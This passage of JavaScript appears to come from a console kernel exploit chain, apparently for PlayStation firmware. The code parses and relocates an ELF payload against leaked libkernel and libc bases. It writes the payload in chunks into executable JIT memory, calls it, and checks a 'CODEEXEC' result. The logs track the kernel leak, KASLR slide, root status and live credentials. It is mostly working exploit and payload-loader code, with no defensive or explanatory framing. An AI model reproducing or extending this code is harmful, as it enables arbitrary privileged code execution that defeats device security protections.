            const dv = new DataView(elfBytes.buffer, elfBytes.byteOffset, elfBytes.byteLength);
            const img = new Uint8Array(P738_IMG_SIZE);
            const magic = (elfBytes[0] | (elfBytes[1] << 8) | (elfBytes[2] << 16) | (elfBytes[3] << 24)) >>> 0;
            const etype = dv.getUint16(0x10, true), mach = dv.getUint16(0x12, true);
            q.elfType = etype;
            const entry = p738U64(elfBytes, 0x18);
            const phoff = p738U64(elfBytes, 0x20);
            const phentsize = dv.getUint16(0x36, true), phnum = dv.getUint16(0x38, true);
            q.elfMagic = magic; q.elfEntry = Number(entry); q.elfPhnum = phnum;
            let ok = (magic === 0x464c457f && (etype === 2 || etype === 3) && mach === 62 && phentsize === 56 && phnum >= 2 && entry > 0n && entry < BigInt(P738_IMG_SIZE));
            let loads = 0, dynOff = -1, dynSize = 0, pFileszTotal = 0;
            if (ok) {
              for (let i = 0; i < phnum; i++) {
                const ph = Number(phoff) + i * phentsize;
                const ptype = dv.getUint32(ph, true);
                const poff = Number(p738U64(elfBytes, ph + 0x08));
                const pvaddr = Number(p738U64(elfBytes, ph + 0x10));
                const pfilesz = Number(p738U64(elfBytes, ph + 0x20));
                const pmemsz = Number(p738U64(elfBytes, ph + 0x28));
                if (ptype === 1) {
                  loads++;
                  if (poff + pfilesz > elfBytes.length || pvaddr + pmemsz > P738_IMG_SIZE || pfilesz > pmemsz) { ok = false; break; }
                  img.set(elfBytes.subarray(poff, poff + pfilesz), pvaddr);
                  pFileszTotal += pfilesz;
                } else if (ptype === 2) {
                  dynOff = pvaddr; dynSize = pfilesz;
                }
              }
            }
            let rela = 0, relaSz = 0, relaEnt = 24;
            let symtab = 0, strtab = 0, strsz = 0, syment = 24;
            let jmprel = 0, pltrelsz = 0, pltrel = 0;
            if (ok && dynOff >= 0) {
              for (let off = dynOff; off + 0x10 <= dynOff + dynSize; off += 0x10) {
                const tag = p738U64(img, off), val = p738U64(img, off + 8);
                if (tag === 0n) break;
                if (tag === 2n) pltrelsz = Number(val);
                else if (tag === 5n) strtab = Number(val);
                else if (tag === 6n) symtab = Number(val);
                else if (tag === 7n) rela = Number(val);
                else if (tag === 8n) relaSz = Number(val);
                else if (tag === 9n) relaEnt = Number(val);
                else if (tag === 0xan) strsz = Number(val);
                else if (tag === 0xbn) syment = Number(val);
                else if (tag === 0x14n) pltrel = Number(val);
                else if (tag === 0x17n) jmprel = Number(val);
              }
            }
            const targets = native_context.targets;
            const libkBase = Number(targets.errno_fn) - impl.lk_errno;
            const libcBase = Number(targets.libc_strerror) - 0x7b5a0;
            const symMap = {};
            const wantNames = ['sceKernelSendNotificationRequest','getpid','malloc','free','memset','memcpy','strlen','strerror'];
            let resolved = 0, missing = '';
            for (let i = 0; i < wantNames.length; i++) {
              const n = wantNames[i];
              const ent = P738_SYMS[n];
              if (!ent) { missing += n + ','; continue; }
              symMap[n] = (ent[0] === 0 ? libkBase : libcBase) + ent[1];
              resolved++;
            }
            const baseAligned = ((libkBase & 0xfff) === 0) && ((libcBase & 0xfff) === 0) &&
              libkBase >= 0x800000000 && libkBase < 0x900000000 && libcBase >= 0x800000000 && libcBase < 0x900000000;
            const notifyMatch = Number(symMap['sceKernelSendNotificationRequest']) === Number(targets.notify_fn);
            const strerrorMatch = Number(symMap['strerror']) === Number(targets.libc_strerror);
            q.resKBase = libkBase; q.resCBase = libcBase;
            q.resAligned = baseAligned; q.resNotifyMatch = notifyMatch; q.resStrerrorMatch = strerrorMatch;
            q.resMode = 'nidtab'; q.resCount = resolved; q.resErr = missing;
            q.resOk = (missing === '' && baseAligned && notifyMatch && strerrorMatch);
            const readStr = (off) => {
              let out = '';
              for (let k = 0; k < 64 && off + k < img.length; k++) {
                const c = img[off + k];
                if (c === 0) break;
                out += String.fromCharCode(c);
              }
              return out;
            };
            let appliedRel = 0, appliedSym = 0, other = 0, unresolved = 0;
            const applyTable = (tbl, sz) => {
              if (!tbl || !sz || sz % 24 !== 0) { if (sz) other++; return; }
              const n = sz / 24;
              for (let i = 0; i < n; i++) {
                const b = tbl + i * 24;
                const ro = Number(p738U64(img, b));
                const ri = p738U64(img, b + 8);
                const ra = p738U64(img, b + 16);
                const rtype = Number(ri & 0xffffffffn);
                const symidx = Number((ri >> 32n) & 0xffffffffn);
                if (ro + 8 > P738_IMG_SIZE) { other++; continue; }
                if (rtype === 8) {
                  p738PutU64(img, ro, BigInt.asUintN(64, BigInt(q.jxRxAddr) + ra));
                  appliedRel++;
                } else if (rtype === 1 || rtype === 6 || rtype === 7) {
                  if (!symtab || !strtab || !symidx || !syment) { unresolved++; continue; }
                  const symOff = symtab + symidx * syment;
                  if (symOff + 4 > P738_IMG_SIZE) { unresolved++; continue; }
                  const nameOff = p738U32(img, symOff) >>> 0;
                  const name = readStr(strtab + nameOff);
                  const addr = symMap[name];
                  if (((typeof addr === 'number' && Number.isSafeInteger(addr)) || typeof addr === 'bigint')) {
                    p738PutU64(img, ro, rtype === 1 ? BigInt.asUintN(64, BigInt(addr) + ra) : BigInt(addr));
                    appliedSym++;
                  } else unresolved++;
                } else other++;
              }
            };
            if (ok) {
              applyTable(rela, relaSz);
              if (pltrel === 7) applyTable(jmprel, pltrelsz); else if (pltrelsz) other++;
            }
            ok = ok && loads >= 2 && appliedRel >= 2 && appliedSym >= 7 && other === 0 && unresolved === 0;
            q.elfLoads = loads; q.elfRela = appliedRel; q.elfSym = appliedSym; q.elfUnresolved = unresolved; q.elfOther = other; q.elfPfilesz = pFileszTotal;
            q.elfOk = ok;
            q.jxEntry = ok ? (q.jxRxAddr + Number(entry)) : 0;
            if (ok) {
              q.jxImg = img; q.jxChunk = 0; q.jxChunksOk = 0;
              write_buffer(q.srcBuf, img.subarray(0, P738_CHUNK));
              q.jxWrote = true;
            } else { q.jxImg = null; q.jxWrote = false; }
          } catch (e) { q.jxWrote = false; q.elfOk = false; q.jxEntry = 0; q.jxImg = null; }
          try {
            const rp = q.sPage;
            q.notifyPtr = rp;
            write_buffer(rp, new Uint8Array(0xc30));
            write32(rp + 0x10, 0xffffffff);
            write32(rp + 0x2c, 1);
            write_string(rp + 0x2d, 'FORGE ELF SYM HOME');
            write_string(rp + 0x42d, 'cxml://psnotification/tex_icon_system');
            q.notifyPrep = true;
          } catch (e) { q.notifyPrep = false; }
          try {
            const cp = q.drOut;
            q.ctxPtr = cp;
            write_buffer(cp, new Uint8Array(0x100));
            write64(cp + 0x00, P738_MAGIC);
            write64(cp + 0x08, q.out1);
            write64(cp + 0x18, native_context.targets.syscall_wrapper);
            write64(cp + 0x20, 0);
            write64(cp + 0x28, q.notifyPtr);
            write64(cp + 0x30, q.pid);
            write64(cp + 0x48, 1000);
            write64(cp + 0x58, 500500);
            q.ctxPrep = true;
          } catch (e) { q.ctxPrep = false; }
          if (q.jxWrote && q.notifyPrep && q.ctxPrep && q.elfOk && q.jxTrunc === 0) q.jxStep = 'write'; else toVerify();
        } else toVerify();
        p738Sync('P738JX', `step=map|rx=0x${q.jxRxAddr.toString(16)}|rw=0x${q.jxRwAddr.toString(16)}|rxOk=${rxOk ? 1 : 0}|rwOk=${rwOk ? 1 : 0}|trunc=${q.jxTrunc}|wrote=${q.jxWrote ? 1 : 0}|img=0x${P738_IMG_SIZE.toString(16)}|chunks=${P738_CHUNKS}|src=${q.elfSrc}|len=${q.elfLen}|xfErr=${q.elfErr}|elfOk=${q.elfOk ? 1 : 0}|eType=${q.elfType}|eEntry=0x${q.elfEntry.toString(16)}|ePh=${q.elfPhnum}|loads=${q.elfLoads}|pFilesz=0x${q.elfPfilesz.toString(16)}|rela=${q.elfRela}|sym=${q.elfSym}|unres=${q.elfUnresolved}|other=${q.elfOther}|res=${q.resMode}|resOk=${q.resOk ? 1 : 0}|resCnt=${q.resCount}|resErr=${q.resErr}|al=${q.resAligned ? 1 : 0}|nm=${q.resNotifyMatch ? 1 : 0}|sm=${q.resStrerrorMatch ? 1 : 0}|libk=0x${q.resKBase.toString(16)}|libc=0x${q.resCBase.toString(16)}|nprep=${q.notifyPrep ? 1 : 0}|cprep=${q.ctxPrep ? 1 : 0}|ctx=0x${q.ctxPtr.toString(16)}|entry=0x${q.jxEntry.toString(16)}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'write') {
        const idx = q.jxChunk;
        const off = idx * P738_CHUNK;
        const len = Math.min(P738_CHUNK, P738_IMG_SIZE - off);
        const s1 = rv('jxWSeek'), ww = rv('jxWWrite');
        const ok = (s1 === off && ww === len);
        if (ok) {
          q.jxChunksOk++;
          q.jxChunk++;
          if (q.jxChunk < P738_CHUNKS) {
            const noff = q.jxChunk * P738_CHUNK;
            const nlen = Math.min(P738_CHUNK, P738_IMG_SIZE - noff);
            write_buffer(q.srcBuf, q.jxImg.subarray(noff, noff + nlen));
            q.jxStep = 'write';
          } else {
            q.jxStep = 'final';
          }
        } else toVerify();
        p738Sync('P738JX', `step=write|chunk=${idx}|ok=${ok ? 1 : 0}|seek=${s1}|w=${ww}|len=${len}|chunksOk=${q.jxChunksOk}|rw=0x${q.jxRwAddr.toString(16)}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'final') {
        const s2 = rv('jxWSeekAll'), rr = rv('jxWRead');
        q.jxCopied = (s2 === 0 && rr === P738_IMG_SIZE);
        if (q.jxCopied) q.jxStep = 'call'; else toVerify();
        p738Sync('P738JX', `step=final|seek=${s2}|r=${rr}|want=${P738_IMG_SIZE}|ok=${q.jxCopied ? 1 : 0}|chunksOk=${q.jxChunksOk}|rw=0x${q.jxRwAddr.toString(16)}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'call') {
        const raw = v[q.ridx['jxCall']];
        const raw64 = (raw === null || raw === undefined) ? 0n : BigInt.asUintN(64, raw);
        const eax = rv('jxCall');
        q.jxEax = eax; q.jxRet = raw64;
        let mem = 0n;
        try { const b = read_memory(q.out1, 8, 'P738JXMEM'); mem = p738U64(b, 0); } catch (e) {}
        let magicOut = 0n, pidRet = 0n, notifyRet = 0n, sum = 0n, relocVal = 0n, errnoRet = 0n;
        let mallocPtr = 0n, strlenRet = 0n, memDataOk = 0n, getpidRet = 0n;
        try {
          const b = read_memory(q.ctxPtr, 0xa0, 'P738CTX');
          magicOut = p738U64(b, 0x10); pidRet = p738U64(b, 0x38); notifyRet = p738U64(b, 0x40); sum = p738U64(b, 0x50); relocVal = p738U64(b, 0x60); errnoRet = p738U64(b, 0x68);
          mallocPtr = p738U64(b, 0x70); strlenRet = p738U64(b, 0x78); memDataOk = p738U64(b, 0x80); getpidRet = p738U64(b, 0x88);
        } catch (e) {}
        q.jxMem = mem;
        q.jxMemOk = (mem === P738_MAGIC && magicOut === P738_MAGIC && memDataOk === 1n);
        q.jxRetOk = (raw64 === P738_RET_HOME);
        q.jxPidOk = (pidRet === BigInt(q.pid) && getpidRet === BigInt(q.pid));
        q.jxNotifyOk = (notifyRet === 0n);
        q.jxSumOk = (sum === P738_LOOP_SUM);
        q.jxRelocOk = (relocVal === P738_RELOC_VAL);
        q.jxErrnoOk = (errnoRet === 1n);
        q.jxMallocOk = (mallocPtr !== 0n);
        q.jxStrlenOk = (strlenRet === 5n);
        q.jxOk = q.jxMemOk && q.jxRetOk && q.jxPidOk && q.jxNotifyOk && q.jxSumOk && q.jxRelocOk && q.jxErrnoOk && q.jxMallocOk && q.jxStrlenOk;
        toVerify();
        p738Sync('P738JX', `step=call|eax=0x${(eax >>> 0).toString(16)}|ret=0x${raw64.toString(16)}|retOk=${q.jxRetOk ? 1 : 0}|pid=${q.pid}|pidRet=${pidRet}|getpidRet=${getpidRet}|pidOk=${q.jxPidOk ? 1 : 0}|notifyRet=${notifyRet}|notifyOk=${q.jxNotifyOk ? 1 : 0}|sum=${sum}|sumOk=${q.jxSumOk ? 1 : 0}|reloc=0x${relocVal.toString(16)}|relocOk=${q.jxRelocOk ? 1 : 0}|malloc=0x${mallocPtr.toString(16)}|mallocOk=${q.jxMallocOk ? 1 : 0}|strlen=${strlenRet}|strlenOk=${q.jxStrlenOk ? 1 : 0}|memData=${memDataOk}|mem=0x${mem.toString(16)}|magicOut=0x${magicOut.toString(16)}|memOk=${q.jxMemOk ? 1 : 0}|CODEEXEC=${q.jxOk ? 1 : 0}|err=${err}|phase=${q.phase}`);
        return false;
      }
      toVerify();
      p738Sync('P738JX', `step=unknown:${q.jxStep}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'cleanup') {
      if (q.cleanupN > 0) q.cleanupCur = q.cleanupStartUsed + q.cleanupN;
      const err = p738ReadErrno(v, q);
      if (R === P738_ROUNDS - 1) {
        p738Sync('P738$', `leak=${q.leak}|slide=0x${q.slide.toString(16)}|ready=${q.exploitReady ? 1 : 0}|hit=${q.hitFd}|rootOk=${q.rootOk ? 1 : 0}|pid=${q.pid}|dmap=0x${q.dmapBase.toString(16)}|alias=0x${q.dmapAlias.toString(16)}|pageOk=${q.pageOk ? 1 : 0}|aliasOk=${q.aliasOk ? 1 : 0}|verifyOk=${q.verifyOk ? 1 : 0}|rootFinal=${q.dbgRootFinal ? 1 : 0}|cleanup=${q.cleanupCur}|rangeEnd=${q.cleanupEnd}|testOk=${q.testOk ? 1 : 0}|copyOk=${q.pageCopyOk ? 1 : 0}|gpuDirect=${q.gpuDirectOk ? 1 : 0}|liveCred=0x${q.liveCred.toString(16)}|jitBits=${q.jitBitsOk ? 1 : 0}|jxOk=${q.jxOk ? 1 : 0}|elfOk=${q.elfOk ? 1 : 0}|elfSrc=${q.elfSrc}|elfErr=${q.elfErr}|elfLoads=${q.elfLoads}|elfRela=${q.elfRela}|elfSym=${q.elfSym}|elfUnres=${q.elfUnresolved}|chunksOk=${q.jxChunksOk}|res=${q.resMode}|resOk=${q.resOk ? 1 : 0}|resCnt=${q.resCount}|jxRet=0x${q.jxRet.toString(16)}|jxRetOk=${q.jxRetOk ? 1 : 0}|jxPidOk=${q.jxPidOk ? 1 : 0}|jxNotifyOk=${q.jxNotifyOk ? 1 : 0}|jxSumOk=${q.jxSumOk ? 1 : 0}|jxRelocOk=${q.jxRelocOk ? 1 : 0}|jxMallocOk=${q.jxMallocOk ? 1 : 0}|jxStrlenOk=${q.jxStrlenOk ? 1 : 0}|jxMem=0x${q.jxMem.toString(16)}|phase=${q.phase}|err=${err}`);
        return true;
      }
      return false;
    }
    return false;
  }
  return false;
}
